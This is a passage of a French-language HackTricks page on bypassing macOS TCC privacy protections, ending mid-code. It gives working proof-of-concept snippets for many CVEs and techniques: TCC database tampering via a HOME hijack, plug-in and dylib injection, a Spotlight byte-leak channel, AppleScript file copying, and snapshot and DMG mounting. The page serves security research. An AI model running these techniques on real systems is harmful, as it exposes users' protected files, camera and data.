# <span class="translation-source-anchor" id="macos-tcc-bypasses"></span>Contournements de TCC sur macOS

{{#include ../../../../../banners/hacktricks-training.md}}

Pour le stockage des autorisations TCC et l’attribution de l’expéditeur et de la cible d’Automation, consultez la [présentation de TCC sur macOS](../index.html#identify-apple-events-sender-and-target-grants).

## <span class="translation-source-anchor" id="by-functionality"></span>Par fonctionnalité

### <span class="translation-source-anchor" id="write-bypass"></span>Contournement de l’écriture

Ce n’est pas un contournement, c’est simplement ainsi que fonctionne TCC : **il ne protège pas contre l’écriture**. Si Terminal **n’a pas accès en lecture au dossier Bureau d’un utilisateur, il peut tout de même y écrire** :

```shell-session
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % echo asd > Desktop/lalala
username@hostname ~ % ls Desktop
ls: Desktop: Operation not permitted
username@hostname ~ % cat Desktop/lalala
asd
```

L’**attribut étendu `com.apple.macl`** est ajouté au nouveau **fichier** afin d’autoriser l’**application qui l’a créé** à le lire.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="tcc-clickjacking"></span>Détournement de clics TCC

Il est possible de **superposer une fenêtre à l’invite TCC** pour que l’utilisateur l’**accepte** sans s’en rendre compte. Vous trouverez une preuve de concept dans [TCC-ClickJacking](https://github.com/breakpointHQ/TCC-ClickJacking).<sup>[[18]](#references)</sup>

<figure><img src="broken-reference" alt=""><figcaption><p><a href="https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg">https://github.com/breakpointHQ/TCC-ClickJacking/raw/main/resources/clickjacking.jpg</a></p></figcaption></figure>

### <span class="translation-source-anchor" id="tcc-request-by-arbitrary-name"></span>Requête TCC sous un nom arbitraire

Un attaquant peut **créer des applications portant n’importe quel nom** (par ex. Finder, Google Chrome…) dans le **`Info.plist`** et leur faire demander l’accès à un emplacement protégé par TCC. L’utilisateur pensera que c’est l’application légitime qui demande cet accès.\
De plus, il est possible de **retirer l’application légitime du Dock et d’y placer la fausse**, de sorte que lorsque l’utilisateur clique sur cette dernière (qui peut utiliser la même icône), elle puisse appeler l’application légitime, demander des autorisations TCC et exécuter un logiciel malveillant, faisant croire à l’utilisateur que l’application légitime a demandé l’accès.<sup>[[2]](#references)</sup>

<figure><img src="https://lh7-us.googleusercontent.com/Sh-Z9qekS_fgIqnhPVSvBRmGpCXCpyuVuTw0x5DLAIxc2MZsSlzBOP7QFeGo_fjMeCJJBNh82f7RnewW1aWo8r--JEx9Pp29S17zdDmiyGgps1hH9AGR8v240m5jJM8k0hovp7lm8ZOrbzv-RC8NwzbB8w=s2048" alt="" width="375"><figcaption></figcaption></figure>

Plus d’informations et preuve de concept :


{{#ref}}
../../../macos-privilege-escalation.md
{{#endref}}

### <span class="translation-source-anchor" id="ssh-bypass"></span>Contournement par SSH

Par défaut, un accès via **SSH bénéficiait de l’accès complet au disque (« Full Disk Access »)**. Pour le désactiver, il faut que SSH figure dans la liste, mais soit désactivé (le supprimer de la liste ne supprimera pas ces privilèges) :<sup>[[2]](#references)</sup>

![Requête TCC sous un nom arbitraire – Contournement par SSH : par défaut, un accès via SSH bénéficiait de l’accès complet au disque (« Full Disk Access »). Pour le désactiver, il faut que SSH figure dans la liste, mais soit désactivé (le supprimer...](<../../../../../images/image (1077).png>)

Vous trouverez ici des exemples de logiciels malveillants qui ont réussi à **contourner cette protection** :

- [https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/) <sup>[[9]](#references)</sup>

> [!CAUTION]
> Notez qu’à présent, pour pouvoir activer SSH, vous devez disposer de l’**accès complet au disque**

### <span class="translation-source-anchor" id="handle-extensions---cve-2022-26767"></span>Gestion des extensions – CVE-2022-26767

L’attribut **`com.apple.macl`** est attribué aux fichiers afin d’autoriser une **application donnée à les lire.** Cet attribut est défini lorsqu’on **fait glisser\&dépose** un fichier sur une application, ou lorsqu’un utilisateur **double-clique** sur un fichier pour l’ouvrir avec l’**application par défaut**.

Un utilisateur pourrait donc **enregistrer une application malveillante** pour gérer toutes les extensions et appeler Launch Services afin d’**ouvrir** n’importe quel fichier (l’application malveillante se verra ainsi accorder l’accès en lecture).<sup>[[23]](#references)</sup>

### iCloud

Avec le droit **`com.apple.private.icloud-account-access`** , il est possible de communiquer avec le service XPC **`com.apple.iCloudHelper`** , qui **fournira des jetons iCloud**.

**iMovie** et **Garageband** disposaient de ce droit, ainsi que d’autres qui le permettaient.

Pour plus d’**informations** sur l’exploitation permettant d’**obtenir des jetons iCloud** grâce à ce droit, consultez la présentation : [**#OBTS v5.0 : « What Happens on your Mac, Stays on Apple's iCloud?! » - Wojciech Regula**](https://www.youtube.com/watch?v=_6e2LhmxVc0)<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="spotlight-importer-leakage-via-darwin-notification-names"></span>Fuite de données d’un importateur Spotlight via les noms de notifications Darwin

Un importateur Spotlight peut lire le fichier que Spotlight transmet à son rappel `GetMetadataForFile`, même lorsqu’un processus normal sans accès complet au disque ne peut pas le lire. Contrairement à l’[injection de code dans un processus autorisé par TCC](../macos-tcc-credential-and-data-theft.md), cette technique nécessite un accès local permettant d’installer un importateur ainsi qu’un événement d’indexation Spotlight correspondant. L’importateur est isolé dans un bac à sable, mais les notifications Darwin ne transportant qu’un nom peuvent transmettre des octets à un écouteur situé en dehors de ce bac à sable. Il s’agit d’un canal de fuite de données, et non d’un moyen d’obtenir les privilèges root ou un accès arbitraire aux fichiers depuis l’importateur.<sup>[[24]](#references)</sup>

Déclarez le type de fichier cible sous `CFBundleDocumentTypes` → `LSItemContentTypes` dans le fichier `Info.plist` de l’importateur, puis installez le bundle dans `~/Library/Spotlight/` ou dans `Contents/Library/Spotlight/` d’une app. Vérifiez l’enregistrement avec `mdimport -L`. La [section consacrée aux importateurs Spotlight](../../../../macos-auto-start-locations.md#spotlight-plugins) explique l’emplacement des bundles et la correspondance des types de fichiers. L’importateur ne reçoit que les fichiers que Spotlight lui attribue ; un importateur existant est généralement prioritaire. Sous macOS 26 Tahoe, `mdimport -i` ne forçait pas de manière fiable l’indexation récursive immédiate lors des tests rapportés, tandis que `mdimport -r ~/Library/Spotlight/Spotlight.mdimporter` demandait la réindexation des UTI revendiqués par cet importateur.<sup>[[24]](#references)</sup>

Pour tester le canal, démarrez un écouteur en dehors du bac à sable avec `notifyutil -w TEST_TEST_TEST`, puis publiez une notification avec `CFNotificationCenterGetDarwinNotifyCenter()` et un objet `NULL`, sans `userInfo`. Contrairement à une notification distribuée avec une charge utile `userInfo`, la notification Darwin ne comporte que son nom. Pour les données binaires, inscrivez l’écouteur externe aux noms décimaux `0` à `255` avec `notify_register_dispatch` ; associez l’enregistrement de chaque rappel à sa valeur d’octet. Dans `GetMetadataForFile`, lisez uniquement le `pathToFile` fourni par Spotlight et envoyez chaque octet sous forme de nom de notification décimal :<sup>[[24]](#references)</sup>

```objectivec
NSData *data = readBytes(pathToFile); // helper reading Spotlight's selected file
const uint8_t *bytes = data.bytes;
for (NSUInteger i = 0; i < data.length; i++) {
    CFStringRef name = CFStringCreateWithFormat(NULL, NULL,
                                                 CFSTR("%u"), bytes[i]);
    CFNotificationCenterPostNotification(CFNotificationCenterGetDarwinNotifyCenter(),
                                         name, NULL, NULL, true);
    CFRelease(name);
}
```

L’écouteur reconstitue la séquence d’octets au lieu de lire lui-même le fichier protégé par TCC. La preuve de concept publiée a récupéré les 64 premiers octets de `knowledgeC.db` depuis un terminal sans accès complet au disque, avec SIP activé sous macOS 26. Le débit est faible et cette méthode ne permet pas de copier de grandes quantités de données de manière fiable : Spotlight peut ne pas indexer ou réindexer le fichier cible, et plusieurs instances de l’importateur peuvent entrelacer les flux de notifications. Consultez [Débogage et contournement du bac à sable macOS](../../macos-sandbox/macos-sandbox-debug-and-bypass/) pour découvrir d’autres mécanismes de franchissement des limites du bac à sable.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="ktccserviceappleevents--automation"></span>kTCCServiceAppleEvents / Automatisation

Une app disposant de l’autorisation **`kTCCServiceAppleEvents`** pourra **contrôler d’autres apps**. Cela signifie qu’elle pourrait **abuser des autorisations accordées aux autres apps**.<sup>[[2]](#references)</sup>

Pour plus d’informations sur les scripts Apple, consultez :


{{#ref}}
macos-apple-scripts.md
{{#endref}}

Par exemple, si une app dispose de l’**autorisation d’automatisation sur `iTerm`**, comme dans cet exemple où **`Terminal`** a accès à iTerm :

<figure><img src="../../../../../images/image (981).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="over-iterm"></span>Via iTerm

Terminal, qui n’a pas accès à la FDA, peut appeler iTerm, qui y a accès, et l’utiliser pour effectuer des actions :

```applescript:iterm.script
tell application "iTerm"
    activate
    tell current window
        create tab with default profile
    end tell
    tell current session of current window
        write text "cp ~/Desktop/private.txt /tmp"
    end tell
end tell
```

```bash
osascript iterm.script
```

#### <span class="translation-source-anchor" id="over-finder"></span>Via Finder

Ou, si une app a accès via Finder, elle peut exécuter un script comme celui-ci :

```applescript
set a_user to do shell script "logname"
tell application "Finder"
set desc to path to home folder
set copyFile to duplicate (item "private.txt" of folder "Desktop" of folder a_user of item "Users" of disk of home) to folder desc with replacing
set t to paragraphs of (do shell script "cat " & POSIX path of (copyFile as alias)) as text
end tell
do shell script "rm " & POSIX path of (copyFile as alias)
```

## <span class="translation-source-anchor" id="by-app-behaviour"></span>Comportement de l’app

### CVE-2020–9934 - TCC <a href="#c19b" id="c19b"></a>

Le **démon tccd en espace utilisateur** utilisait la variable d’**environnement** **`HOME`** pour accéder à la base de données TCC des utilisateurs située dans : **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`**

Selon [cette publication sur Stack Exchange](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686) et puisque le démon TCC s’exécute via `launchd` dans le domaine de l’utilisateur actuel, il est possible de **contrôler toutes les variables d’environnement** qui lui sont transmises.<sup>[[19]](#references)</sup>\
Ainsi, un **attaquant pouvait définir la variable d’environnement `$HOME`** dans **`launchctl`** pour qu’elle pointe vers un **répertoire** **contrôlé**, **redémarrer** le démon **TCC** , puis **modifier directement la base de données TCC** pour s’octroyer **toutes les autorisations TCC disponibles** sans jamais solliciter l’utilisateur final.<sup>[[1]](#references)</sup>\
Preuve de concept :

```bash
# reset database just in case (no cheating!)
$> tccutil reset All
# mimic TCC's directory structure from ~/Library
$> mkdir -p "/tmp/tccbypass/Library/Application Support/com.apple.TCC"
# cd into the new directory
$> cd "/tmp/tccbypass/Library/Application Support/com.apple.TCC/"
# set launchd $HOME to this temporary directory
$> launchctl setenv HOME /tmp/tccbypass
# restart the TCC daemon
$> launchctl stop com.apple.tccd && launchctl start com.apple.tccd
# print out contents of TCC database and then give Terminal access to Documents
$> sqlite3 TCC.db .dump
$> sqlite3 TCC.db "INSERT INTO access
                   VALUES('kTCCServiceSystemPolicyDocumentsFolder',
                   'com.apple.Terminal', 0, 1, 1,
X'fade0c000000003000000001000000060000000200000012636f6d2e6170706c652e5465726d696e616c000000000003',
                   NULL,
                   NULL,
                   'UNUSED',
                   NULL,
                   NULL,
                   1333333333333337);"
# list Documents directory without prompting the end user
$> ls ~/Documents
```

### CVE-2021-30761 - Notes

Notes avait accès aux emplacements protégés par TCC, mais toute note nouvellement créée était **stockée dans un emplacement non protégé**. Un attaquant pouvait donc demander à Notes de copier un fichier protégé dans une note, puis accéder aux données ainsi obtenues depuis l’emplacement non protégé :

<figure><img src="../../../../../images/image (476).png" alt=""><figcaption></figcaption></figure>

### CVE-2021-30782 - Translocation

Le binaire `/usr/libexec/lsd`, associé à la bibliothèque `libsecurity_translocate`, disposait du droit `com.apple.private.nullfs_allow`, qui lui permettait de créer un montage **nullfs** , ainsi que du droit `com.apple.private.tcc.allow` avec **`kTCCServiceSystemPolicyAllFiles`** pour accéder à tous les fichiers.

Il était possible d’ajouter l’attribut de quarantaine à « Library », d’appeler le service XPC **`com.apple.security.translocation`** , puis celui-ci montait Library à l’emplacement **`$TMPDIR/AppTranslocation/d/d/Library`** , où tous les documents présents dans Library pouvaient être **consultés**.

### <span class="translation-source-anchor" id="cve-2024-44131---fileprovider-symlink-race"></span>CVE-2024-44131 - Course critique sur un lien symbolique de FileProvider

Les apps qui délèguent les opérations sur les fichiers à un **assistant privilégié** (ici, **`fileproviderd`** / `Files.app`) copient ou déplacent des éléments **pour le compte de l’utilisateur** ; la copie s’exécute donc avec les privilèges de l’assistant, et non ceux de l’appelant.

Jamf Threat Labs a montré qu’il est possible de provoquer une **condition de course** lors de la validation du lien symbolique effectuée avant l’opération : au lieu de placer le lien symbolique sur le **dernier** composant du chemin (qui est vérifié), l’attaquant remplace un répertoire **intermédiaire** du chemin **une fois la copie commencée**. L’assistant privilégié suit alors le lien contrôlé par l’attaquant et lit ou écrit dans des emplacements protégés par TCC **sans jamais afficher d’invite**.<sup>[[5]](#references)</sup>

Les répertoires dont le chemin n’est **pas** protégé par un UUID aléatoire (par exemple `~/Library/Mobile Documents/com~apple~CloudDocs`) sont les cibles les plus faciles, car l’attaquant peut prédire le chemin complet à viser.

> [!TIP]
> Voici le schéma générique à rechercher : **tout processus privilégié qui résout un chemin plusieurs fois** (vérifier puis utiliser, ou `rename()`/`copyfile()` qui résolvent séparément la source et la destination) peut être victime d’une condition de course si un répertoire au milieu du chemin est remplacé. Seuls `O_NOFOLLOW_ANY`, `openat()` sur un descripteur de fichier de répertoire déjà ouvert, ou `realpath()` suivi d’une nouvelle validation ferment réellement cette fenêtre de vulnérabilité.

Plus d’informations dans [**l’analyse de Jamf Threat Labs**](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/).<sup>[[5]](#references)</sup>

### SQLITE_SQLLOG_DIR

`libsqlite3` peut être compilée avec `SQLITE_ENABLE_SQLLOG`, ce qui ajoute un mécanisme de journalisation piloté par des variables d’environnement ([`test_sqllog.c` en amont](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)) :<sup>[[6]](#references)</sup>

- **`SQLITE_SQLLOG_DIR=path`** – pour **chaque base de données ouverte**, **une copie du fichier de base de données** ainsi qu’un journal des instructions SQL sont écrits dans `path` (le répertoire doit déjà exister).
- **`SQLITE_SQLLOG_REUSE_FILES=0`** – créer **une nouvelle copie à chaque fois** qu’une base de données est ouverte ou attachée, au lieu d’en réutiliser une.
- **`SQLITE_SQLLOG_CONDITIONAL`** – ne journaliser une connexion que si un fichier `<database>-sqllog` se trouve à côté de la base de données principale.

Si vous pouvez injecter cette variable dans un processus disposant de **FDA** et qui ouvre des bases de données SQLite, il **copiera volontiers ces bases de données protégées** dans un répertoire que vous contrôlez. Comme le nom du fichier de destination est dérivé de données contrôlées par un attaquant, **un lien symbolique placé à destination** transforme ce même mécanisme en **écriture arbitraire de fichier** avec les privilèges du processus cible.

### **SQLITE_AUTO_TRACE**

Si la variable d’environnement **`SQLITE_AUTO_TRACE`** est définie, la bibliothèque **`libsqlite3.dylib`** commencera à **journaliser** toutes les requêtes SQL. De nombreuses applications utilisaient cette bibliothèque ; il était donc possible de journaliser toutes leurs requêtes SQLite.<sup>[[22]](#references)</sup>

Plusieurs applications Apple utilisaient cette bibliothèque pour accéder aux informations protégées par TCC.

```bash
# Set this env variable everywhere
launchctl setenv SQLITE_AUTO_TRACE 1
```

### <span class="translation-source-anchor" id="hunting-for-env-var-driven-file-writes"></span>Rechercher les écritures de fichiers déclenchées par des variables d’environnement

Les deux exemples précédents illustrent la même technique générique, et il vaut la peine d’en rechercher d’autres : **les frameworks chargés dans des apps disposant de privilèges TCC exposent souvent des variables d’environnement de débogage ou de journalisation qui amènent le processus à créer un fichier à un chemin contrôlé par l’appelant**.

Procédure pour les trouver :

1. Choisissez une cible disposant de FDA ou d’une autre autorisation TCC intéressante (`Music`, `TV`, `Terminal`, agents MDM...) et répertoriez les frameworks auxquels elle est liée (`otool -L`, `vmmap`).
2. Recherchez dans ces frameworks les chaînes `getenv` : `strings -a /System/Library/Frameworks/<X>.framework/<X> | grep -iE '^[A-Z0-9_]{6,}$'`.
3. Définissez les variables candidates avec `launchctl setenv NAME /path/you/control`, lancez l’app et observez son activité sur le système de fichiers avec `fs_usage -w -f filesys <pid>` ou `sudo fs_usage | grep <path>`.
4. Si le processus **crée ou renomme** un fichier dans votre répertoire, vous disposez d’un mécanisme d’écriture : pointez la destination vers un lien symbolique (ou provoquez une course sur un répertoire intermédiaire, comme dans le CVE-2024-44131 mentionné plus haut) pour rediriger l’écriture vers `~/Library/Application Support/com.apple.TCC/TCC.db`.

> [!TIP]
> Deux éléments limitent cette possibilité. Premièrement, **les variables `DYLD_*` sont ignorées par les binaires à environnement d’exécution renforcé** , sauf si l’app inclut la [autorisation `com.apple.security.cs.allow-dyld-environment-variables`](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables) (« une valeur booléenne qui indique si l’app peut être affectée par les variables d’environnement de l’éditeur de liens dynamique, que vous pouvez utiliser pour injecter du code dans le processus de votre app ») — voir aussi [Notarisation : l’environnement d’exécution renforcé](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/). Deuxièmement, Apple supprime les variables de débogage propres à chaque framework dès qu’elles sont signalées ; une variable qui fonctionnait dans une version de macOS disparaît souvent dans la suivante. Si une app refuse silencieusement de se lancer après que vous en avez défini une, considérez que cette variable a déjà été filtrée.<sup>[[7]](#references)[[8]](#references)</sup>

Consultez [MacOS Dyld Hijacking et DYLD_INSERT_LIBRARIES](../../../macos-proces-abuse/macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md) pour découvrir l’astuce équivalente avec les variables de l’éditeur de liens.

### <span class="translation-source-anchor" id="apple-remote-desktop"></span>Bureau à distance Apple

En tant que root, vous pouvez activer ce service, et **l’agent ARD aura un accès complet au disque** , ce dont un utilisateur pourrait ensuite abuser pour lui faire copier une nouvelle **base de données TCC de l’utilisateur**.

## <span class="translation-source-anchor" id="by-nfshomedirectory"></span>Via **NFSHomeDirectory**

TCC utilise une base de données dans le dossier HOME de l’utilisateur pour contrôler l’accès aux ressources propres à cet utilisateur, à l’emplacement **$HOME/Library/Application Support/com.apple.TCC/TCC.db**.\
Par conséquent, si l’utilisateur parvient à redémarrer TCC avec une variable d’environnement $HOME pointant vers un **autre dossier**, il pourrait créer une nouvelle base de données TCC dans **/Library/Application Support/com.apple.TCC/TCC.db** et tromper TCC afin qu’il accorde n’importe quelle autorisation TCC à n’importe quelle app.

> [!TIP]
> Notez qu’Apple utilise le paramètre enregistré dans le profil de l’utilisateur, dans l’attribut **`NFSHomeDirectory`** , comme **valeur de `$HOME`**. Ainsi, si vous compromettez une application disposant des autorisations nécessaires pour modifier cette valeur (**`kTCCServiceSystemPolicySysAdminFiles`**), vous pouvez **exploiter** cette option pour contourner TCC.

### [CVE-2020–9934 - TCC](#c19b) <a href="#c19b" id="c19b"></a>

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility"></span>[CVE-2020-27937 - Utilitaire d’annuaire](#cve-2020-27937-directory-utility-1)

### CVE-2021-30970 - Powerdir

Le **premier POC** utilise [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/) et [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/) pour modifier le dossier **HOME** de l’utilisateur.

1. Obtenez un blob _csreq_ pour l’app cible.
2. Placez un faux fichier _TCC.db_ contenant les accès requis et le blob _csreq_ .
3. Exportez l’entrée Directory Services de l’utilisateur avec [**dsexport**](https://www.unix.com/man-page/osx/1/dsexport/).
4. Modifiez l’entrée Directory Services pour changer le répertoire personnel de l’utilisateur.
5. Importez l’entrée Directory Services modifiée avec [**dsimport**](https://www.unix.com/man-page/osx/1/dsimport/).
6. Arrêtez le processus _tccd_ de l’utilisateur, puis redémarrez-le.

Le deuxième POC utilisait **`/usr/libexec/configd`** , qui disposait de `com.apple.private.tcc.allow` avec la valeur `kTCCServiceSystemPolicySysAdminFiles`.\
Il était possible d’exécuter **`configd`** avec l’option **`-t`** ; un attaquant pouvait alors spécifier un **bundle personnalisé à charger**. Par conséquent, l’exploit **remplace** la méthode **`dsexport`** et **`dsimport`** pour modifier le répertoire personnel de l’utilisateur par une injection de code dans **`configd`**.

Pour en savoir plus, consultez le [**rapport original**](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/).<sup>[[11]](#references)</sup>

## <span class="translation-source-anchor" id="by-process-injection"></span>Par injection de processus

Il existe différentes techniques pour injecter du code dans un processus et abuser de ses privilèges TCC :


{{#ref}}
../../../macos-proces-abuse/
{{#endref}}

De plus, la méthode d’injection de processus la plus couramment utilisée pour contourner TCC consiste à utiliser des **plug-ins (chargement de bibliothèques)**.\
Les plug-ins sont du code supplémentaire, généralement sous forme de bibliothèques ou de fichiers plist, qui sera **chargé par l’application principale** et exécuté dans son contexte. Par conséquent, si l’application principale avait accès à des fichiers restreints par TCC (via des autorisations accordées ou des droits), le **code personnalisé y aura également accès**.

### <span class="translation-source-anchor" id="cve-2020-27937---directory-utility-1"></span>CVE-2020-27937 - Utilitaire d’annuaire

L’application `/System/Library/CoreServices/Applications/Directory Utility.app` disposait du droit **`kTCCServiceSystemPolicySysAdminFiles`**, chargeait des plug-ins ayant l’extension **`.daplug`** et **n’utilisait pas le runtime renforcé** .

Pour exploiter cette CVE, le **`NFSHomeDirectory`** est **modifié** (en abusant du droit précédent) afin de **prendre le contrôle de la base de données TCC de l’utilisateur** et de contourner TCC.

Pour plus d’informations, consultez le [**rapport d’origine**](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/).<sup>[[12]](#references)</sup>

### CVE-2020-29621 - Coreaudiod

Le binaire **`/usr/sbin/coreaudiod`** disposait des droits `com.apple.security.cs.disable-library-validation` et `com.apple.private.tcc.manager`. Le premier **permettait l’injection de code** et le second lui donnait le droit de **gérer TCC**.

Ce binaire permettait de charger des **plug-ins tiers** depuis le dossier `/Library/Audio/Plug-Ins/HAL`. Il était donc possible de **charger un plug-in et d’abuser des autorisations TCC** à l’aide de cette preuve de concept :<sup>[[13]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <Security/Security.h>

extern void TCCAccessSetForBundleIdAndCodeRequirement(CFStringRef TCCAccessCheckType, CFStringRef bundleID, CFDataRef requirement, CFBooleanRef giveAccess);

void add_tcc_entry() {
    CFStringRef TCCAccessCheckType = CFSTR("kTCCServiceSystemPolicyAllFiles");

    CFStringRef bundleID = CFSTR("com.apple.Terminal");
    CFStringRef pureReq = CFSTR("identifier \"com.apple.Terminal\" and anchor apple");
    SecRequirementRef requirement = NULL;
    SecRequirementCreateWithString(pureReq, kSecCSDefaultFlags, &requirement);
    CFDataRef requirementData = NULL;
    SecRequirementCopyData(requirement, kSecCSDefaultFlags, &requirementData);

    TCCAccessSetForBundleIdAndCodeRequirement(TCCAccessCheckType, bundleID, requirementData, kCFBooleanTrue);
}

__attribute__((constructor)) static void constructor(int argc, const char **argv) {

    add_tcc_entry();

    NSLog(@"[+] Exploitation finished...");
    exit(0);
```

Pour plus d’informations, consultez le [**rapport d’origine**](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/).<sup>[[13]](#references)</sup>

### <span class="translation-source-anchor" id="device-abstraction-layer-dal-plug-ins"></span>Plug-ins Device Abstraction Layer (DAL)

Les applications système qui ouvrent un flux caméra via Core Media I/O (applications disposant de **`kTCCServiceCamera`**) chargent **dans le processus ces plug-ins** , situés dans `/Library/CoreMediaIO/Plug-Ins/DAL` (non restreint par SIP).

Il suffit d’y stocker une bibliothèque dotée du **constructeur** habituel pour **injecter du code**.

Plusieurs applications Apple étaient vulnérables à cette attaque.

### Firefox

L’application Firefox disposait des droits `com.apple.security.cs.disable-library-validation` et `com.apple.security.cs.allow-dyld-environment-variables` :<sup>[[14]](#references)</sup>

```xml
codesign -d --entitlements :- /Applications/Firefox.app
Executable=/Applications/Firefox.app/Contents/MacOS/firefox

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "https://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.cs.allow-unsigned-executable-memory</key>
    <true/>
    <key>com.apple.security.cs.disable-library-validation</key>
    <true/>
    <key>com.apple.security.cs.allow-dyld-environment-variables</key><true/>
    <true/>
    <key>com.apple.security.device.audio-input</key>
    <true/>
    <key>com.apple.security.device.camera</key>
    <true/>
    <key>com.apple.security.personal-information.location</key>
    <true/>
    <key>com.apple.security.smartcard</key>
    <true/>
</dict>
</plist>
```

Pour en savoir plus sur la façon d’exploiter facilement cette faille, [**consultez le rapport d’origine**](https://wojciechregula.blog/post/how-to-rob-a-firefox/).<sup>[[14]](#references)</sup>

### CVE-2020-10006

Le binaire `/system/Library/Filesystems/acfs.fs/Contents/bin/xsanctl` disposait des droits **`com.apple.private.tcc.allow`** et **`com.apple.security.get-task-allow`**, qui permettaient d’injecter du code dans le processus et d’utiliser les privilèges TCC.

### CVE-2023-26818 - Telegram

Telegram disposait des droits **`com.apple.security.cs.allow-dyld-environment-variables`** et **`com.apple.security.cs.disable-library-validation`** ; il était donc possible d'en abuser pour **accéder à ses autorisations** , par exemple pour enregistrer avec la caméra. Vous pouvez [**retrouver la charge utile dans le rapport**](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/).<sup>[[15]](#references)</sup>

Notez que, pour utiliser la variable d'environnement afin de charger une bibliothèque, un **fichier plist personnalisé** a été créé pour injecter cette bibliothèque, puis **`launchctl`** a été utilisé pour la lancer :<sup>[[15]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
       <key>Label</key>
        <string>com.telegram.launcher</string>
        <key>RunAtLoad</key>
        <true/>
        <key>EnvironmentVariables</key>
        <dict>
          <key>DYLD_INSERT_LIBRARIES</key>
          <string>/tmp/telegram.dylib</string>
        </dict>
        <key>ProgramArguments</key>
        <array>
  <string>/Applications/Telegram.app/Contents/MacOS/Telegram</string>
        </array>
        <key>StandardOutPath</key>
        <string>/tmp/telegram.log</string>
        <key>StandardErrorPath</key>
        <string>/tmp/telegram.log</string>
</dict>
</plist>
```

```bash
launchctl load com.telegram.launcher.plist
```

## <span class="translation-source-anchor" id="by-open-invocations"></span>Par des appels à open

Il est possible d'appeler **`open`** , même dans un bac à sable.

### <span class="translation-source-anchor" id="terminal-scripts"></span>Scripts Terminal

Il est assez courant d'accorder l'**accès complet au disque (FDA)** à Terminal, du moins sur les ordinateurs utilisés par les personnes du milieu technique. Il est également possible d'exécuter des scripts **`.terminal`** avec cet accès.

Les scripts **`.terminal`** sont des fichiers plist comme celui-ci, contenant la commande à exécuter dans la clé **`CommandString`** :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Une application pourrait écrire un script Terminal dans un emplacement tel que /tmp et le lancer à l'aide d'une commande comme :

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Par montage

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - contournement de TCC et élévation de privilèges via mount_apfs

**N'importe quel utilisateur** (même sans privilèges) peut créer et monter un instantané Time Machine, puis **accéder à TOUS les fichiers** de cet instantané.\
Le **seul privilège** requis est que l'application utilisée (comme `Terminal`) dispose de l'**accès complet au disque** (FDA) (`kTCCServiceSystemPolicyAllfiles`), qui doit être accordé par un administrateur.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Une explication plus détaillée est [**disponible dans le rapport original**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 et CVE-2021-30808 - Montage par-dessus un fichier TCC

Même si le fichier de la base de données TCC était protégé, il était possible de **monter un nouveau fichier TCC.db par-dessus le répertoire** :

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
